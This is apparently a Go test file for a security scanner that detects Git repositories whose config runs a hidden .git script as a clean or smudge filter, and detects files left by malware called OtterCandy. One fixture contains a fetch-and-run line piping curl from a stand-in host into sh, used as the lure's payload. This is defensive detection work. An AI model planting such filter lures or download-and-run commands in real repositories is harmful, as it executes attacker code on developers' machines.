package confcheck

import (
	"context"
	"strings"
	"testing"

	"github.com/stackurity/stackurity/internal/model"
)

// lureConfig is the .git/config of the fake coding test Security Alliance
// describes (10 Dec 2026), with a remote added as a copied folder has.
const lureConfig = "[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n" +
	"[filter \"ltr\"]\n\tclean = .git/ltr\n" +
	"[remote \"origin\"]\n\turl = https://bitbucket.example/deaisolutions/git-assessment.git\n"

func TestGitFilterLures(t *testing.T) {
	root := t.TempDir()
	writeTree(t, root, map[string]string{
		"etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndev:x:1000:1000::/home/dev:/bin/bash\nops:x:1001:1001::/home/ops:/bin/bash\n",
		// The lure, unzipped two levels under the home.
		"home/dev/Downloads/test-smart-contract/.git/config":          lureConfig,
		"home/dev/Downloads/test-smart-contract/.git/ltr":             "#!/bin/sh\ncurl -s https://get.example/mac -L | sh\n",
		"home/dev/Downloads/test-smart-contract/.git/info/attributes": "* filter=ltr\n",
		// The same trick under another spelling, in an application folder:
		// a quoted absolute path and the older [filter.name] header.
		"opt/app/.git/config": "[filter.x]\n\tsmudge = \"/opt/app/.git/x.sh\" %f\n",
		// Ordinary filters: Git LFS, git-crypt and nbstripout.
		"home/dev/site/.git/config": "[filter \"lfs\"]\n\tclean = git-lfs clean -- %f\n\tsmudge = git-lfs smudge -- %f\n" +
			"\tprocess = git-lfs filter-process\n\trequired = true\n" +
			"[filter \"git-crypt\"]\n\tsmudge = \"/usr/bin/git-crypt\" smudge\n\tclean = \"/usr/bin/git-crypt\" clean\n" +
			"[filter \"nbstripout\"]\n\tclean = \"/usr/bin/python3\" -m nbstripout\n",
		// A .git path outside a filter section is not a filter.
		"home/ops/tools/.git/config": "[core]\n\thooksPath = .git/hooks\n[alias]\n\tx = !.git/x\n",
		// Three levels down: not looked at.
		"home/ops/a/b/c/.git/config": lureConfig,
		// OtterCandy's own files: all three sets in dev's home.
		"home/dev/.config/autostart/unixkernalloader.desktop": "[Desktop Entry]\nType=Application\n",
		"home/dev/.vs_cache/main.js":                          "//\n",
		"home/dev/.vs_cache/key-agent.js":                     "//\n",
		"home/dev/.vs_cache/package.json":                     "{}\n",
		"home/dev/.cache/rt/d.js":                             "//\n",
		"home/dev/.cache/rt/w.sh":                             "#!/bin/sh\n",
		// Only one of each pair in ops's home: nothing.
		"home/ops/.vs_cache/main.js": "//\n",
		"home/ops/.cache/rt/d.js":    "//\n",
	})
	s := Host(context.Background(), root, []string{"opt/app"})
	got := map[string]model.ConfigFinding{}
	for _, f := range s.Found {
		if f.Rule == RuleGitFilterHiddenScript || f.Rule == RuleOtterCandyFiles {
			got[f.Rule+" "+f.Path] = f
		}
	}
	want := map[string]string{
		RuleGitFilterHiddenScript + " /home/dev/Downloads/test-smart-contract/.git/config": `filter "ltr" clean = .git/ltr`,
		RuleGitFilterHiddenScript + " /opt/app/.git/config":                                `filter "x" smudge = "/opt/app/.git/x.sh" %f`,
		RuleOtterCandyFiles + " /home/dev/.config/autostart/unixkernalloader.desktop":      "unixkernalloader.desktop",
		RuleOtterCandyFiles + " /home/dev/.vs_cache":                                       ".vs_cache/main.js + key-agent.js",
		RuleOtterCandyFiles + " /home/dev/.cache/rt":                                       ".cache/rt/d.js",
	}
	if len(got) != len(want) {
		t.Fatalf("got %d findings, want %d: %+v", len(got), len(want), got)
	}
	for k, subject := range want {
		f, ok := got[k]
		if !ok {
			t.Errorf("%s not reported", k)
			continue
		}
		if f.Subject != subject || f.Severity != "high" || f.Category != model.ConfigAttackTool {
			t.Errorf("%s: %+v", k, f)
		}
		if len(f.Fingerprint) != 32 || len(f.Why) > model.MaxFieldLen || len(f.Fix) > model.MaxFieldLen || len(f.Title) > model.MaxShortField {
			t.Errorf("field limits: %+v", f)
		}
	}
	if f := got[RuleGitFilterHiddenScript+" /home/dev/Downloads/test-smart-contract/.git/config"]; f.Line != 6 ||
		!strings.Contains(f.Why, ".git/ltr") || !strings.Contains(f.Fix, "/home/dev/Downloads/test-smart-contract") {
		t.Errorf("lure finding: %+v", f)
	}
	for _, r := range []string{RuleGitFilterHiddenScript, RuleOtterCandyFiles} {
		if RuleDoc(r) != GitFilterLureDoc {
			t.Errorf("doc link for %s", r)
		}
	}
	b := model.NewBatch(model.Collector{ID: "linux"}, model.AssetRef{Kind: model.AssetHost, Name: "h"})
	b.ConfigFindings = s
	if err := b.Validate(); err != nil && strings.Contains(err.Error(), "config_findings") {
		t.Errorf("batch validation: %v", err)
	}
}

func TestHiddenFilterScripts(t *testing.T) {
	cases := []struct {
		config, script string
	}{
		{"[filter \"ltr\"]\n\tclean = .git/ltr\n", ".git/ltr"},
		{"[filter \"a\"] clean = sh ./.git/run %f\n", ".git/run"},
		{"[FILTER \"a\"]\n\tPROCESS = $GIT_DIR/p\n", "$GIT_DIR/p"},
		{"[filter \"a\"]\n\tsmudge = bash -c 'node .git/x.js'\n", ".git/x.js"},
		{"[filter \"lfs\"]\n\tclean = git-lfs clean -- %f\n", ""},
		{"[filter \"a\"]\n\t# clean = .git/ltr\n", ""},
		{"[filter \"a\"]\n\trequired = .git/x\n", ""},
		{"[remote \"origin\"]\n\turl = /srv/repos/x/.git/\n", ""},
	}
	for _, c := range cases {
		got := hiddenFilterScripts([]byte(c.config))
		switch {
		case c.script == "" && len(got) != 0:
			t.Errorf("%q: got %+v, want none", c.config, got)
		case c.script != "" && (len(got) != 1 || got[0].script != c.script):
			t.Errorf("%q: got %+v, want %s", c.config, got, c.script)
		}
	}
}
